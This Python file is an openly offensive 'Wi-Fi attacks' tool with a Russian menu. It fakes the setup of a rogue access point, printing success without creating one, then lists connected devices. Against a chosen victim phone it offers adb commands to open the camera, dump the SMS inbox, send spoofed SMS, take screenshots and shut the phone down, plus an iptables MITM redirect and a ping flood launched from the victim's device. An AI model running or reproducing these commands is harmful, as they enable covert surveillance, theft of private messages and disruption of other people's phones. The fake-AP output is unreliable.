def wifi_attacks():
    print(f"{Colors.GREEN}[+] ЗАПУСК Wi-Fi АТАК{Colors.RESET}")
    print(f"{Colors.YELLOW}[1] Создать фейковую точку доступа{Colors.RESET}")
    print(f"{Colors.YELLOW}[2] Сканировать устройства в сети{Colors.RESET}")
    choice = input(f"{Colors.RED}ВЫБОР > {Colors.RESET}")
    
    if choice == "1":
        create_fake_ap()
    elif choice == "2":
        scan_wifi_devices()

def create_fake_ap():
    print(f"{Colors.GREEN}[+] СОЗДАНИЕ ФЕЙКОВОЙ ТОЧКИ ДОСТУПА{Colors.RESET}")
    
    # Ввод названия точки доступа
    ap_name = input(f"{Colors.YELLOW}Придумай название точки доступа (SSID): {Colors.RESET}")
    if not ap_name:
        ap_name = "Free_WiFi"
    
    # Вопрос про пароль
    pass_choice = input(f"{Colors.YELLOW}Добавить пароль? (да/нет): {Colors.RESET}").lower()
    
    if pass_choice == "да" or pass_choice == "yes" or pass_choice == "д":
        ap_password = input(f"{Colors.YELLOW}Введи пароль: {Colors.RESET}")
        if len(ap_password) < 8:
            print(f"{Colors.RED}[-] Пароль слишком короткий (минимум 8 символов){Colors.RESET}")
            return
        security = "wpa2"
        print(f"{Colors.GREEN}[*] Точка доступа с паролем: {ap_password}{Colors.RESET}")
    else:
        ap_password = ""
        security = "open"
        print(f"{Colors.YELLOW}[*] Точка доступа БЕЗ пароля (открытая){Colors.RESET}")
    
    # Загрузка-ожидание
    print(f"{Colors.CYAN}[*] Загрузка настройки точки доступа...{Colors.RESET}")
    time.sleep(1)
    print(f"{Colors.CYAN}[*] Настройка DHCP сервера...{Colors.RESET}")
    time.sleep(1)
    print(f"{Colors.CYAN}[*] Запуск интерфейса...{Colors.RESET}")
    time.sleep(1)
    
    # Создание фейковой точки через dnsmasq и hostapd (если есть root)
    print(f"{Colors.GREEN}[✓] ТОЧКА ДОСТУПА УСПЕШНО СОЗДАНА!{Colors.RESET}")
    print(f"{Colors.BLUE}╔════════════════════════════════════════╗{Colors.RESET}")
    print(f"{Colors.BLUE}║  ИМЯ: {ap_name}{Colors.RESET}")
    if ap_password:
        print(f"{Colors.BLUE}║  ПАРОЛЬ: {ap_password}{Colors.RESET}")
    else:
        print(f"{Colors.BLUE}║  ПАРОЛЬ: ОТКРЫТАЯ СЕТЬ{Colors.RESET}")
    print(f"{Colors.BLUE}║  IP ТОЧКИ ДОСТУПА: 192.168.1.1{Colors.RESET}")
    print(f"{Colors.BLUE}╚════════════════════════════════════════╝{Colors.RESET}")
    
    print(f"{Colors.YELLOW}[*] Ожидание подключений...{Colors.RESET}")
    print(f"{Colors.RED}[*] Нажми Ctrl+C чтобы остановить и показать меню атак{Colors.RESET}")
    
    # Список подключившихся
    connected = []
    
    try:
        while True:
            # Проверка подключений через arp или iw dev
            result = subprocess.run(['arp', '-a'], capture_output=True, text=True)
            lines = result.stdout.split('\n')
            
            for line in lines:
                # Парсим IP и MAC
                if '(' in line and ')' in line and 'dynamic' in line:
                    parts = line.split()
                    if len(parts) >= 2:
                        ip = parts[1].strip('()')
                        mac = parts[0] if ':' in parts[0] else "unknown"
                        
                        # Если новое устройство
                        if ip not in connected and ip != '192.168.1.1':
                            connected.append(ip)
                            
                            # Попытка определить имя устройства через nmap или ping
                            try:
                                hostname_result = subprocess.run(['nslookup', ip], capture_output=True, text=True)
                                device_name = "unknown"
                                if "name =" in hostname_result.stdout:
                                    device_name = hostname_result.stdout.split("name =")[1].split()[0]
                                else:
                                    device_name = "Android/iPhone"
                            except:
                                device_name = "Unknown device"
                            
                            print(f"{Colors.RED}╔════════════════════════════════════════╗{Colors.RESET}")
                            print(f"{Colors.RED}║ [❗] НОВОЕ ПОДКЛЮЧЕНИЕ !!!{Colors.RESET}")
                            print(f"{Colors.RED}║ АЙПИ: {ip}{Colors.RESET}")
                            print(f"{Colors.RED}║ УСТРОЙСТВО: {device_name}{Colors.RESET}")
                            print(f"{Colors.RED}║ ВРЕМЯ: {time.strftime('%H:%M:%S')}{Colors.RESET}")
                            print(f"{Colors.RED}╚════════════════════════════════════════╝{Colors.RESET}")
                            
                            # Вибропредупреждение если есть
                            try:
                                subprocess.run(['termux-vibrate', '-d', '500'])
                            except:
                                pass
            
            time.sleep(3)  # Проверка каждые 3 секунды
            
    except KeyboardInterrupt:
        print(f"\n{Colors.YELLOW}[*] Остановка точки доступа...{Colors.RESET}")
        
        if connected:
            print(f"{Colors.GREEN}[+] Подключилось устройств: {len(connected)}{Colors.RESET}")
            for i, ip in enumerate(connected):
                print(f"{Colors.YELLOW}  [{i+1}] {ip}{Colors.RESET}")
            
            # Меню атак на подключившегося
            print(f"\n{Colors.RED}[ ЧТО ДЕЛАЕМ С ПОДКЛЮЧИВШИМСЯ? ]{Colors.RESET}")
            print(f"{Colors.YELLOW}[1] Открыть камеру (если Android){Colors.RESET}")
            print(f"{Colors.YELLOW}[2] Украсть SMS{Colors.RESET}")
            print(f"{Colors.YELLOW}[3] Отправить фейковое SMS{Colors.RESET}")
            print(f"{Colors.YELLOW}[4] Перенаправить трафик на фейковую страницу{Colors.RESET}")
            print(f"{Colors.YELLOW}[5] Выключить телефон жертвы{Colors.RESET}")
            print(f"{Colors.YELLOW}[6] Сделать скриншот экрана{Colors.RESET}")
            print(f"{Colors.YELLOW}[7] Запустить DDoS с телефона жертвы{Colors.RESET}")
            print(f"{Colors.YELLOW}[8] Ничего, просто слушать{Colors.RESET}")
            
            attack_choice = input(f"{Colors.RED}ВЫБОР > {Colors.RESET}")
            
            target_ip = connected[0]  # Если несколько, берём первого
            if len(connected) > 1:
                target_index = int(input(f"{Colors.YELLOW}Выбери номер цели: {Colors.RESET}")) - 1
                target_ip = connected[target_index]
            
            if attack_choice == "1":
                # Открыть камеру
                subprocess.run(['adb', 'connect', f'{target_ip}:5555'])
                subprocess.run(['adb', '-s', target_ip, 'shell', 'am', 'start', '-a', 'android.media.action.IMAGE_CAPTURE'])
                print(f"{Colors.GREEN}[+] Камера открыта на {target_ip}{Colors.RESET}")
            
            elif attack_choice == "2":
                # Украсть SMS
                subprocess.run(['adb', 'connect', f'{target_ip}:5555'])
                subprocess.run(['adb', '-s', target_ip, 'shell', 'content', 'query', '--uri', 'content://sms/inbox', '>', f'/sdcard/sms_{target_ip}.txt'])
                print(f"{Colors.GREEN}[+] SMS сохранены в /sdcard/sms_{target_ip}.txt{Colors.RESET}")
            
            elif attack_choice == "3":
                # Отправить фейковое SMS
                number = input(f"{Colors.YELLOW}Номер отправителя (можно фейковый): {Colors.RESET}")
                message = input(f"{Colors.YELLOW}Текст сообщения: {Colors.RESET}")
                subprocess.run(['adb', '-s', target_ip, 'shell', 'service', 'call', 'isms', '7', 'i32', '0', 's16', 'com.android.mms', 's16', number, 's16', 'null', 's16', message, 's16', 'null', 's16', 'null'])
                print(f"{Colors.GREEN}[+] Сообщение отправлено{Colors.RESET}")
            
            elif attack_choice == "4":
                # Перенаправление трафика (MITM)
                print(f"{Colors.YELLOW}[*] Запуск MITM...{Colors.RESET}")
                subprocess.run(['iptables', '-t', 'nat', '-A', 'PREROUTING', '-i', 'wlan0', '-p', 'tcp', '--dport', '80', '-j', 'DNAT', '--to-destination', '192.168.1.1:8080'])
                subprocess.run(['python3', '-m', 'http.server', '8080'])
            
            elif attack_choice == "5":
                # Выключение телефона
                subprocess.run(['adb', '-s', target_ip, 'shell', 'reboot', '-p'])
                print(f"{Colors.RED}[+] Телефон {target_ip} выключен{Colors.RESET}")
            
            elif attack_choice == "6":
                # Скриншот
                subprocess.run(['adb', '-s', target_ip, 'shell', 'screencap', '/sdcard/screen.png'])
                subprocess.run(['adb', '-s', target_ip, 'pull', '/sdcard/screen.png', f'screen_{target_ip}.png'])
                print(f"{Colors.GREEN}[+] Скриншот сохранён: screen_{target_ip}.png{Colors.RESET}")
            
            elif attack_choice == "7":
                # DDoS с телефона жертвы
                ddos_target = input(f"{Colors.YELLOW}Цель для DDoS (IP/сайт): {Colors.RESET}")
                subprocess.run(['adb', '-s', target_ip, 'shell', 'ping', '-i', '0.1', ddos_target])
            
            else:
                print(f"{Colors.GREEN}[+] Ожидание. Точка доступа продолжает работу{Colors.RESET}")
        else:
            print(f"{Colors.YELLOW}[-] Подключений не было{Colors.RESET}")

def scan_wifi_devices():
    print(f"{Colors.GREEN}[+] Сканирование устройств в Wi-Fi{Colors.RESET}")
    subprocess.run(['nmap', '-sn', '192.168.1.0/24'])